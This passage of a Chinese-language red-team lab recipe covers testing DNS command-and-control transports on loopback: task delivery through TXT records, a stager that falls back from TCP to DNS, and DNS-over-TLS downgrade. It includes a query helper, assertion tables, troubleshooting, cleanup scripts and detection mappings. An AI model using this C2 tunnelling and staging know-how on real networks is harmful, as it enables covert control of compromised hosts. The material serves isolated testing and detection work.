    p.add_argument('--expect-hex', default=None, help='expected decoded TXT or A/AAAA RDATA hex')
    p.add_argument('--expect-ttl', type=int, default=None)
    a = p.parse_args()
    if a.selftest:
        return selftest()
    if not (1 <= a.port <= 65535) or a.timeout <= 0 or not (0 <= a.edns <= 65535):
        print(json.dumps({'fatal': 'E_ARG', 'msg': 'port/timeout/edns out of range'}))
        return 1
    qtype_num = {'A': 1, 'TXT': 16, 'AAAA': 28}[a.qtype]
    try:
        res = query(a.server, a.port, a.name, qtype_num, a.timeout, a.edns, a.follow_tc)
    except (OSError, ValueError) as exc:
        print(json.dumps({'fatal': 'E_NET', 'err': str(exc)}))
        return 2
    print(json.dumps(res, ensure_ascii=False, sort_keys=True))
    fail = ''
    if a.expect_rcode is not None and res['rcode'] != a.expect_rcode:
        fail = f'rcode {res["rcode"]} != expect {a.expect_rcode}'
    elif a.expect_ttl is not None and (not res['ttls'] or any(t != a.expect_ttl for t in res['ttls'])):
        fail = f'ttls {res["ttls"]} != expect {a.expect_ttl}'
    elif a.expect_hex is not None:
        got = res['txt_b32_decoded_hex'] if a.qtype == 'TXT' else (
            res['a_items'][0] if a.qtype == 'A' and res['a_items'] else (
                res['aaaa_items'][0] if a.qtype == 'AAAA' and res['aaaa_items'] else ''))
        if got.lower() != a.expect_hex.lower():
            fail = f'payload hex {got[:32]}... != expected'
    if fail:
        print(json.dumps({'assert_fail': fail}))
        return 3
    return 0


if __name__ == '__main__':
    sys.exit(main())
```

校验命令：

- 离线自检（不打开套接字）：`python -B dns_lab_query.py --selftest` → 预期 stdout `selftest ok: dns_query_parse no_socket=1` 且退出码 0。
- 网络不可达分支：对无监听 UDP 端口运行查询（超时设 `--timeout 1`）→ 预期退出码 2（`fatal: E_NET`）。
- 断言不符分支：查询成功但传入错误的 `--expect-hex` → 预期退出码 3（stdout 末行 `assert_fail` 说明差异）。

## 6. 契约对齐与日志/配置校验

1. **D02 四层合并与日志**：61、70、62 均遵循 `命令行参数 > CSKF_* 环境变量 > JSON 字段 > 编译期默认宏`。程序退出码语义统一为 `0` 成功、`1` 参数/用法错误（`E_ARG`/`E_NOT_FOUND`）、`2` 网络/超时（`E_NET`/`E_TIMEOUT`）、`3` 校验/帧/JSON 错误（`E_VERIFY`/`E_FRAME`/`E_JSON`）、`4` 权限或绑定拒绝（`E_PERM`）。注意卡内细粒度错误码可能把协议层的 `E_NOT_FOUND` 写进日志 `rc=1`，但**服务端进程本身继续运行**，此时应断言「应答 DNS RCODE 为 3」而不是断言「服务端进程退出 1」。
2. **自产 JSONL 不是系统遥测**：stderr 重定向文件里的 JSON Lines 可用 `jq -c . <日志文件> >/dev/null` 校验每行是合法 JSON；Windows 若用 `Start-Process -RedirectStandardError` 已直接落原始 stderr 字节，不要用 PowerShell `2>` 把原生命令 stderr 重定向成 UTF-16 或夹带空行的文件再喂给 `jq`。
3. **JSON 配置文件校验**（如需改用 `cskf.json` 而非命令行参数）：写 UTF-8 无 BOM、顶层为对象、无重复键与注释，并用 `jq -e . cskf.json >/dev/null` 检查。注意各卡专有选项（61 的 `--task-file`/`--upstream-file`、70 的 `--role`、62 的 `--mode`/`--rounds`/`--strict`）不全是 JSON 字段（例如 61 的 `task_file` 需按卡内 JSON 字段表核对，70 的 `role` 仅命令行 `--role` 指定），所以本配方主命令全部显式用命令行传这些专有项，最不易踩坑。
4. **D03/D04 信封边界**：61、70、62 都不承载 D03 JSON 信封与 D04 HTTP 端点；只有 12 按 D03 信封工作，但缺同布局服务端（G-DNS-2）。不要在验收报告里把 70 拉到的 `stage_src.bin` 或 61 的 `task.bin` 写成「D04 服务端下发的 echo 任务已完成」，它们只是编解码/传输测试字节。

## 7. 验收断言总表

### 7.1 正向与边界断言（按从零复现顺序）

下表中的「预期判据」均为可观察退出码、stdout 文本、文件哈希或 DNS RCODE/TTL/负载，不含虚构实测数值。每条断言在独立快照或干净基线上运行时记录对应证据编号。

| 断言编号 | 关联卡/路径 | 操作与前置 | 可观察成功判据 | 失败时的首要排查 |
| --- | --- | --- | --- | --- |
| D21-A01 | 环境前置 | 网卡/端口基线与快照完成；检查本配方端口无冲突 | 5353、5354、9443、1853、18530 无既有监听（9443 仅服务端启动后出现）；系统 DNS 配置与实验前基线一致 | 端口被既有服务占用：换本配方其他高端口（70 的 UDP 53 除外）或停用冲突的自建测试服务，不改生产服务 |
| D21-A02 | 61 离线自检 | 有 `vendor/` 或本地 `miekg/dns` 缓存时构建 61 并运行 `--selftest` | 编译退出 0；`--selftest` 退出 0，stdout 含 `selftest ok` 与 `no_bind=1` | 离线无模块缓存：标环境缺口并跳过路径 A，继续路径 B/C；不现场联网拉依赖 |
| D21-A03 | 61 TXT 编解码 | 61 监听 `127.0.0.1:5353`，`--task-file task.bin`（16 B） | `dns_lab_query.py` 查 `1.a1b2c3d4e5f60718.lab.test TXT` 退出 0，RCODE=0、TTL 全为 60、base32 解码 hex 与 `task.bin` 完全一致 | 查 `--expect-hex` 不符先查任务文件是否被编辑器加了换行/BOM |
| D21-A04 | 61 A/AAAA 视图 | 同实例查 `<seq>` 的 A 与 AAAA | A 查询 `a_items` 首项等于 `up.bin` 前 4 字节 hex（`01020304`），AAAA 为前 16 字节 hex，TTL=60 | 把 A 的 4 字节当可连 IP 去连接属误用；只比对 hex 数据 |
| D21-A05 | 61 NXDOMAIN | 查询 `1.nothex.lab.test` 与 `1.a1b2c3d4e5f60718.other.test` | 两次辅助器调用均退出 0（因 `--expect-rcode 3` 成立），JSON `rcode=3`；61 进程仍存活；stderr 有 `dns.nxdomain` | 若返回 NOERROR，检查查询名后缀是否真落在 61 的 `<DNS_DOMAIN>` 且剥离后恰好 2 标签 |
| D21-A06 | 61 重传缓存 | 同 `(session,seq=3,qtype=TXT)` 连查两次不同随机事务 ID | 两次响应 TXT 字节完全相同；stderr JSONL 出现 `dns.cache.hit` 事件（或关停统计 `cache_hit_total ≥ 1`） | 检查两次查询是否隔了超过 `<DNS_TTL>` 秒（缓存已过期） |
| D21-A07 | 61 TC 截断与 TCP | 用 380 B `task_big.bin` 启动 61；先 `--no-follow-tc` 再默认跟随 TC | 第 1 步 `--expect-rcode 0` 退出 0 且输出 `"tc": true`（无 Answer 故不查 TTL）；第 2 步自动改 TCP 后退出 0、`transport` 为 `tcp`、完整 hex 等于 380 B 文件且 TTL=60 | 若 TCP 连接被拒说明只起了 UDP 或旧进程未退出；核对 61 的 UDP/TCP 双监听与 5353 防火墙 |
| D21-A08 | 61 SERVFAIL 保护 | `--max-txt-bytes 64` 重启 61 查 `task_big.bin` 对应 qname | 查询返回 `rcode=2`（`--expect-rcode 2` 退出 0）；61 进程仍存活；stderr 出现 `dns.frame`/`E_FRAME`（rc=3 日志字段） | 若返回 NXDOMAIN 说明 qname 后缀/标签不合法而非任务超限，先查 qname |
| D21-A09 | 70 自检与 TCP 优先 | 70 server 监听 9443+UDP53；client 连 9443 | 两端 `--selftest` 退出 0；client 退出 0，stdout 含 `stage2 bytes written: 4096 via tcp`；SHA-256 与源一致 | 服务端 UDP 53 绑定失败（退出 4 `E_PERM`）：用管理员/root/网络命名空间重启服务端 |
| D21-A10 | 70 纯 DNS TXT 回退 | 70 server 正常运行；client 故意用 `--staging-port 19443`（无监听） | client 退出 0，stdout 含 `stage2 bytes written: 4096 via dns`；stderr 有 `tcp.failed`；输出文件与源逐字节相同 | 若退出 2 查 UDP 53 是否被宿主机防火墙拦截或客户端未在服务端同一命名空间；若退出 3 查 `<STAGE_ZONE>` 两端是否一致 |
| D21-A11 | 70 双失败不写文件 | 停掉 70 server（确认 PID 退出），client 连无服务的 host/zone | client 退出码 2（`E_NET`/`E_TIMEOUT`）；客户端目标 `<STAGE2_PATH>` 文件**不存在**（无半截文件） | 若退出 0 说明旧 server 未停干净或端口被另一实例占用；按 PID 核对 |
| D21-A12 | 62 DoT 证书与查询 | 用 4.3 证书启动 62 server（1853），client 信任该 CA | server/client `--selftest` 退出 0；client 正常 `--rounds 2` 退出 0，日志含 `dot.conn.ready` 与 `dot.query.recv` | 握手失败看 SAN 是否含 `IP:127.0.0.1`、ALPN 是否 `dot`、`--dot-port` 两端是否一致 |
| D21-A13 | 62 空闲重连 | client 加 `--dot-idle-s 1 --gap-ms 1200 --rounds 2` | 退出 0；stderr 出现 `dot.conn.idle_close` 且在它之后有第二次 `dot.conn.ready` | 确认客户端与服务端同时设置了兼容的读空闲超时（服务端也按 `<DOT_IDLE_S>` 设读截止时间） |
| D21-A14 | 62 降级与 strict | client 的 `--dot-port 18530` 指向无监听端口，`--dns-server 127.0.0.1:5354` 指向 62 `--mode udp` | 非 strict 退出 0，日志同时有 `dot.downgrade` 与 `dns.fallback.used`；加 `--strict` 后退出码 **2**；UDP 模拟端日志有查询记录 | 若回退也失败（strict/non-strict 均非 0）查 5354 UDP 监听与 `<DNS_SERVER>` 端口写法是否漏了 `:5354` |
| D21-A15 | 62 证书失败 strict（可选） | 另建不受信 CA2 作为 client `--tls-ca`，再指向正常 server | 非 strict 退出 0（降级 UDP 成功），`--strict` 退出码 **3**（`E_VERIFY`），日志 `dot.conn.handshake_failed`/`dot.downgrade` | 若没触发证书失败而是触发 `E_NET`，说明 CA 路径写错导致根本没加载服务端或连错端口 |

### 7.2 负向跨卡拼接断言（证明不兼容边界，不作为「配方跑通」加分项之外的掩盖）

| 断言编号 | 场景 | 预期现象与判据 | 说明 |
| --- | --- | --- | --- |
| D21-NEG-1 | 12（按源码布局构造的查询名，或实机运行 12 `--mode dns` 单轮）向 61 查询 `<seq>-<total>.<idx>-<count>.data-label…` | 61 回 NXDOMAIN（rcode=3）并计 `nxdomain_total`/`dns.nxdomain`；若直接跑 12 对 61 的 `--max-beacons 1`：12 因块查询反复 NXDOMAIN/不可重试或超时最终非零退出（NXDOMAIN 属不可重试拒绝或信封缺失分支，具体退出码按 12 表为 2 或 3），61 仍存活 | 证明 G-DNS-1/G-DNS-2：61 要求 `<seq>.<session>` 恰好 2 标签，12 的首标签含连字符且标签数远超 2 |
| D21-NEG-2 | 用 `dns_lab_query.py` 按 61 查询名直接查 70 服务端（`--name 1.a1b2c3d4e5f60718.stage.lab.test`） | 70 服务端回 NXDOMAIN（卡 70 约定非 `s<seq>.<STAGE_ZONE>` 或 seq 越界回 NXDOMAIN），断言 `--expect-rcode 3` 成立 | 证明 70 的查询名文法 `s<seq>` 与 61 的 `<seq>.<session>` 也不通用；本命令零改码、可在 70 server 运行时直接执行 |

### 7.3 遥测观测核对（辅助印证，不能替代业务断言）

- **Zeek / 网络侧**：在隔离镜像口或离线 pcap 上，Zeek `dns.log` 记录查询名（`query`）、`qtype_name`（`TXT`/`A`/`AAAA`）、`rcode_name`（`NOERROR`/`NXDOMAIN`/`SERVFAIL`）与响应长度；路径 B 回退期可见同一源对 `stage.lab.test` 下连续 `s0`、`s1`… 的 TXT 查询序列。字段含义与 ATT&CK 对照（T1071.004 DNS、T1572 Protocol Tunneling、T1568.002 高熵子域误报边界等）见 [检测映射-C2网络](../../知识库/检测响应/免杀与终端规避/代码卡/检测映射-C2网络.md)（D15）与 [C2流量与协议特征检测映射](../../知识库/网络流量/控制通道与远程任务/C2流量与协议特征/检测映射.md)。
- **主机侧**：卡 12（若运行其 Windows `DnsQuery_A`）会产生 Sysmon 22（`DnsQuery`：`QueryName`、`QueryResults`、`Image`、`ProcessId`）；61/70/62 的 Go 自定义 UDP/TCP 直连在 Windows 上可能不经 Sysmon 22，改看 Sysmon 3（`NetworkConnect` 到 5353/5354/1853/53 与 TCP 回连）与进程命令行（Sysmon 1）。事件字段与采集前提以 [检测映射-主机与内存](../../知识库/检测响应/免杀与终端规避/代码卡/检测映射-主机与内存.md)（D16）和 [Sysmon 日志采集 README](../../知识库/检测响应/Sysmon日志采集/README.md) 为准；采集中先确认事件未丢失，不能用「Sysmon 缺某条日志」反推「绕过成功」。

## 8. 常见失败与排查

| 失败现象 / 退出码 | 可能根因 | 处理方式 |
| --- | --- | --- |
| 61/62 启动退出 4，`E_PERM` | 普通用户绑 53/853 被拒，或端口被其他进程以排他方式占用后系统报权限类错误 | 按本配方改用 5353/1853/5354 非特权端口；`netstat -ano`/`ss -lnup` 查占用 PID |
| 61 启动退出 4 或构建失败提示模块缺失 | 离线无 `miekg/dns` 缓存、`go.sum` 缺失或 GOPROXY 指向外网 | 用离线准备机预生成的 `vendor/` 目录 `-mod=vendor` 构建；无 vendor 则跳过 61 并记录 G-DNS 环境缺口 |
| 61 构建退出或 `--selftest` 报 JSON `E_JSON`（退出 3） | 手工写的 `cskf.json` 带 UTF-8 BOM、尾随逗号、重复键或注释 | 用 `jq -e .` 校验并重写为 UTF-8 无 BOM 纯 JSON；本配方默认传命令行参数绕开复杂 JSON |
| 查询返回 NXDOMAIN（rcode 3）但以为查的是合法任务 | qname 后缀大小写/尾点差异、`<session>` 含大写或非 hex 字符、标签数不为 2、或查到了错误的 `<DNS_DOMAIN>` 后缀 | 固定用全小写 `^[0-9a-f]{16}$` 会话串与十进制 `<seq>`（1–10 位）；核对 61 启动 `--dns-domain` |
| 61 TXT 返回 SERVFAIL（rcode 2） | 任务 base32 编码后总长超过 `<MAX_TXT_BYTES>`（默认 1024） | 减小 `--task-file` 体积或调大 `--max-txt-bytes`（上限 4096）；61 不会截断任务内容，这是防错误重组设计 |
| TC 测试一直拿 `tc=true` 空应答 | 客户端没带 EDNS0 且 UDP 超 512，但客户端或查询脚本未做 TCP 重查 | 本配方辅助器默认 `follow_tc` 自动改 TCP；检查 `--no-follow-tc` 是否误留在完整断言命令里，以及 TCP 5353 是否可达 |
| 辅助器报 `transaction ID mismatch` / `response invalid` | 缓存命中应答未改写事务 ID，或本地另有转发器改写应答；卡 61 源码明确缓存命中时把 `Id` 改写为当前请求 `Id` | 确认对接的是本实验 61 实例而非另一台真实递归解析器（本配方辅助器只向指定 IP:port 发包） |
| 70 服务端启动后立刻退出（UDP 或 TCP 任一失败） | 卡 70 服务端同时绑 TCP `<STAGING_PORT>` 与固定 UDP 53，任一侧绑定失败就关闭另一侧退出 | Windows 用管理员运行服务端；Linux 用 root/网络命名空间；确认没有本机 systemd-resolved 或其他服务占用同一 IP 的 UDP 53 |
| 70 客户端退出 3（`E_VERIFY`）且无输出文件 | 两端 `--stage-zone` 不一致导致读到错域、分片 `base32`/元数据语法错误（非网络类缺片不重试）或总哈希不符 | 核对两端 `--stage-zone` 完全一致；查看 stderr 的 `stage2.failed`/`fatal` `err` 字段定位是元数据还是整段 SHA-256 |
| 62 `--selftest` 或 server 启动退出 3（`E_VERIFY`） | `<TLS_CERT>` 与 `<TLS_KEY>` 不匹配、叶证书 SAN 不含 `<DOT_HOST>`，或把 CSR 未签直接当证书用 | 重跑第 4.3 节步骤并用 `openssl verify -CAfile ca.crt -purpose sslserver` 与 `openssl x509 -ext subjectAltName` 核对 |
| 62 客户端非 strict 也退出 2/3/4 | DoT 失败后回退 UDP `<DNS_SERVER>` 也失败，或响应本身非法（长度 <12、ID 非 0 等） | 检查 62 `--mode udp` 是否已在同一 `--dns-server` 地址端口监听；响应 `rcode=2/4/5` 按卡表分别映射退出 2/4/4 属卡内语义 |
| 后台服务端 Ctrl+C/`kill` 后端口仍被占用 | Windows `Start-Process` 嵌套子进程或 PID 记录文件指向了旧进程；Linux 旧进程还没退出又起新实例 | 只按本实验记录的 PID（并核对进程可执行路径位于 `<LAB_ROOT>` 下）停止；`Get-Process -Id`/`ps -p` 确认退出后再复测端口 |

## 9. 清理与回滚

### 9.1 常规进程与临时配置回滚（不依赖快照）

按「先停客户端/查询器，再停服务端；先恢复系统配置，再删文件与证书」顺序执行。所有 PID 都来自本实验记录的 `*.pid` 文件，且先核对进程路径位于 `<LAB_ROOT>` 下，**绝不按 `dns`、`python` 或 `go` 进程名批量杀进程**。

```bash
# 清理：Linux/bash（仅结束本实验记录 PID 且命令行可执行文件位于 LAB_ROOT 下的进程）
for pf in "$LAB_ROOT/logs"/*.pid; do
  [ -f "$pf" ] || continue
  pid=$(cat "$pf")
  if kill -0 "$pid" 2>/dev/null; then
    exe=$(readlink -f "/proc/$pid/exe" 2>/dev/null || true)
    case "$exe" in
      "$LAB_ROOT"/*) kill -INT "$pid" 2>/dev/null || true ;;
      *) echo "skip non-lab pid=$pid exe=$exe" ;;
    esac
  fi
done
sleep 2
# 复验：上述端口不再由本实验进程监听（ss 输出中本实验 PID 已消失）
ss -ltnup | grep -E ':(5353|5354|1853|9443)\b' || echo 'lab ports released'
```

```powershell
# 清理：Windows PowerShell（只按记录的 PID 与可执行路径双重核对后停止）
Get-ChildItem 'C:\cskf-lab\dns\logs\*.pid.txt' -ErrorAction SilentlyContinue | ForEach-Object {
    $pidVal = [int](Get-Content $_.FullName -Raw).Trim()
    $proc = Get-CimInstance Win32_Process -Filter "ProcessId = $pidVal" -ErrorAction SilentlyContinue
    if ($null -ne $proc -and $proc.ExecutablePath -and
        $proc.ExecutablePath.StartsWith('C:\cskf-lab\dns', [System.StringComparison]::OrdinalIgnoreCase)) {
        Stop-Process -Id $pidVal -Force -ErrorAction SilentlyContinue
    }
}
# 若按 4.2 节可选项改过网卡 DNS（默认流程未改，跳过）：用备份的 ServerAddresses 数组原样恢复
# Set-DnsClientServerAddress -InterfaceIndex <IFIDX> -ServerAddresses <原备份数组>
# 复验端口已无监听：
Get-NetTCPConnection -State Listen -ErrorAction SilentlyContinue |
  Where-Object { $_.LocalPort -in @(5353,5354,1853,9443) }
```

- **Linux 权限复原**：若为跑 70 给二进制加过 `CAP_NET_BIND_SERVICE`（本配方默认不这么做，优先网络命名空间），停止后执行 `setcap -r ./stager-lab`；若用 `unshare -n` 网络命名空间，退出该 shell 即自动销毁命名空间与其中的 53 端口绑定。
- **防火墙与区域复原**：本配方默认只监听回环，不需要新建任何防火墙放行规则或 DNS 转发/存根区域。若跨机扩展时新建了名称以 `CSKF-Lab-DNS-` 开头的测试规则或 `.test` 存根区，只按完整名称删除这些自建项并复核规则数恢复到基线，不用批量清空防火墙规则。

### 9.2 文件、证书与快照回滚

1. 证据留存：在清理临时文件前，按 D17 将脱敏后的 `logs/*.jsonl`、断言输出 JSON、文件 SHA-256 对照表复制到靶场本地证据归档目录（不在正式文档中写死单机路径或链接 `work/`）；私钥 `ca.key`、`server.key` 与含敏感负载的未脱敏抓包**不归档**到长期证据库。
2. 删除私钥与证书文件：删除 `<LAB_ROOT>/certs`（含 CA 私钥、服务端私钥、证书与 `.csr`/`.srl`）。由于本配方 62 全程只用文件 PEM、未导入系统 `Root`/`CA` 存储，正常路径**无需操作证书管理器**；若额外实验导入过测试根，只能按当时记录的精确 `Thumbprint` 删除自建证书，例如 PowerShell：`Get-ChildItem Cert:\CurrentUser\Root | Where-Object { $_.Thumbprint -eq '<THUMBPRINT>' } | Remove-Item`（仅删自建且指纹完全匹配的项），删后用 `certutil -verify` 或检查存储确认已消失。
3. 清理环境变量：在当前实验 shell 清除 `CSKF_*` 与 `GOPROXY`/`GOFLAGS` 临时覆盖（关闭该终端窗口最干净；若全局终端开过用户级变量须确认原值）。
4. 删除 `<LAB_ROOT>`：确认其中没有非本实验生成的文件后，删除整个实验目录（含 `.exe`、无后缀 Go 二进制、`.obj`、`vendor` 副本、`.partial`/`out` 输出和日志）。仓库内 `git status` 应只显示你提交范围内的正式文档改动，无新增二进制或 `*.jsonl`。
5. 快照兜底：若出现过误改系统 DNS、误装信任根、端口异常占用或权限设置混乱，直接关闭 VM 并恢复第 4.1 节基线快照 `<SNAPSHOT_NAME>`，开机后核对 `Get-DnsClientServerAddress`/`/etc/resolv.conf`、证书存储与监听端口回到实验前状态。

## 10. 来源与许可

### 库内文件（链接均已核对存在）

- 契约与规范：[数据契约](../数据契约.md)、[写作规范](../写作规范.md)、[公共约定](公共约定.md)（R-C2X-D02）、[协议与帧格式约定](../../知识库/网络流量/控制通道与远程任务/代码卡/协议与帧格式约定.md)（R-C2X-D03）、[API契约](../../知识库/网络流量/控制通道与远程任务/代码卡/server/API契约.md)（R-C2X-D04，§9.5 OpenSSL 实验 CA 与 §10.1 DNS 语义映射）。
- 参考配方与规范：[隔离靶场与证据规范](隔离靶场与证据规范.md)（R-C2X-D17）、[交付验收清单](交付验收清单.md)（R-C2X-D19）、[离线小模型使用说明](离线小模型使用说明.md)（R-C2X-D20，第 5.2 节 DNS 分支与第 5.5.1 节 `extract_card_blocks.py`）、[最小HTTP-C2套件](最小HTTP-C2套件.md)（R-C2X-D08，配方结构与断言写法参照）、[Sliver与Caldera本地套件](Sliver与Caldera本地套件.md)（R-C2X-D09，可选 Sliver DNS 框架对照）、[SMB-P2P套件](SMB-P2P套件.md)（R-C2X-D22）、[供应链投递演示包](供应链投递演示包.md)（R-C2X-D23）。
- 代码卡：[DNS权威服务端编解码.md](../../知识库/网络流量/控制通道与远程任务/代码卡/transport/DNS权威服务端编解码.md)（R-C2X-61）、[TCP与DNS_stager拉取.md](../../知识库/网络流量/控制通道与远程任务/代码卡/transport/TCP与DNS_stager拉取.md)（R-C2X-70）、[DoT客户端通道.md](../../知识库/网络流量/控制通道与远程任务/代码卡/transport/DoT客户端通道.md)（R-C2X-62）、[DNS与DoH隧道.md](../../知识库/网络流量/控制通道与远程任务/代码卡/channel/DNS与DoH隧道.md)（R-C2X-12）、[DNS标签编码与分片.md](../../知识库/网络流量/控制通道与远程任务/代码卡/sliver/DNS标签编码与分片.md)（R-C2X-04）、[自研DNS与HTTP混合C2服务端.md](../../知识库/网络流量/控制通道与远程任务/代码卡/server/自研DNS与HTTP混合C2服务端.md)（R-C2X-96）、[任务分发器与命令路由表.md](../../知识库/网络流量/控制通道与远程任务/代码卡/implant/任务分发器与命令路由表.md)（R-C2X-129）、[源码对照与部署](../../知识库/网络流量/控制通道与远程任务/代码卡/sliver/源码对照与部署.md)（R-C2X-D05）、[术语表](../../知识库/网络流量/控制通道与远程任务/代码卡/术语表.md)（R-C2X-D18）、[控制通道与远程任务代码卡 README](../../知识库/网络流量/控制通道与远程任务/代码卡/README.md)。
- 检测与遥测：[检测映射-C2网络](../../知识库/检测响应/免杀与终端规避/代码卡/检测映射-C2网络.md)（R-C2X-D15）、[检测映射-主机与内存](../../知识库/检测响应/免杀与终端规避/代码卡/检测映射-主机与内存.md)（R-C2X-D16）、[C2流量与协议特征检测映射](../../知识库/网络流量/控制通道与远程任务/C2流量与协议特征/检测映射.md)、[控制通道审计隔离与停止条件](../../知识库/网络流量/控制通道与远程任务/控制通道审计隔离与停止条件.md)、[Sysmon 日志采集 README](../../知识库/检测响应/Sysmon日志采集/README.md)。
- 任务与认领来源：[RED-C2X-HANDOFF.md](../../RED-C2X-HANDOFF.md)「待补齐范围与后续演化」中的「组装配方与验收缺口」行、「组装配方总表」与「C2 服务端与操作端补缺」等缺口记录。

### 官方文档与标准（转引自上述库内卡已列来源，本次编写取得/核对日期 2026-12-24；未重新联网抓取）

| 来源 | URL | 核对内容 | 许可 |
| --- | --- | --- | --- |
| RFC 1035（Domain Names - Implementation and Specification） | <https://www.rfc-editor.org/rfc/rfc1035> | 标签 ≤63、域名 ≤255、TXT character-string ≤255、UDP 512 基线与 TC 位、TCP 2 字节长度前缀 | IETF Trust 文档许可 |
| RFC 6891（EDNS(0)） | <https://www.rfc-editor.org/rfc/rfc6891> | OPT RR 与 UDP payload 大小协商（辅助器 `--edns` 参数） | IETF Trust 文档许可 |
| RFC 4648（Base16, Base32, Base64） | <https://www.rfc-editor.org/rfc/rfc4648> | §6 base32 字母表 `A–Z2–7` 与无填充解码补 `=` 规则 | IETF Trust 文档许可 |
| RFC 7858 / RFC 8310（DoT 规范与使用轮廓） | <https://www.rfc-editor.org/rfc/rfc7858>、<https://www.rfc-editor.org/rfc/rfc8310> | TCP 853 语义（本配方用非特权 1853）、长度前缀、ALPN `dot` 与认证要求 | IETF Trust 文档许可 |
| RFC 2606（Reserved Top Level DNS Names） | <https://www.rfc-editor.org/rfc/rfc2606> | `.test` 保留测试域用途，不作真实公网注册域名 | IETF Trust 文档许可 |
| Go 标准库与 `miekg/dns` 包文档 | <https://pkg.go.dev/>、<https://pkg.go.dev/github.com/miekg/dns> | `net.Resolver` 自定义 `Dial`、`crypto/tls` 根池与 `ServerName`、`dns.Server`/`dns.TXT` 用法（版本以卡内锁定 Go 1.21/1.22+ 与 `miekg/dns` v1.1.x 为准） | 工具与第三方库归各自发布方及原许可 |

适用条件：上述协议与 API 口径适用于卡内声明的 Go 1.21/1.22+、OpenSSL 3.x 与 Windows SDK 10.0.22621 基线；后续版本行为变化须以官方发布说明与目标平台实测复核。

### 许可

本文正文及自写的 `dns_lab_query.py` 辅助脚本为项目原创内容，采用 **MIT 许可**（项目补写），编写日期 2026-12-24。`extract_card_blocks.py` 来自库内 D20 文档（同为项目原创 MIT 材料）。Go、`miekg/dns`、OpenSSL、MSVC、Sysmon 与 RFC 文档归各自发布方所有，遵守各自原许可，本文仅作引用与出处标注，未复制其受保护源码或正文。文中 IP（`127.0.0.1` 等）、SID/会话 hex、域名、证书主题与文件字节均为隔离靶场测试值，不含真实域名、真实 C2 地址、真实凭据或私钥。
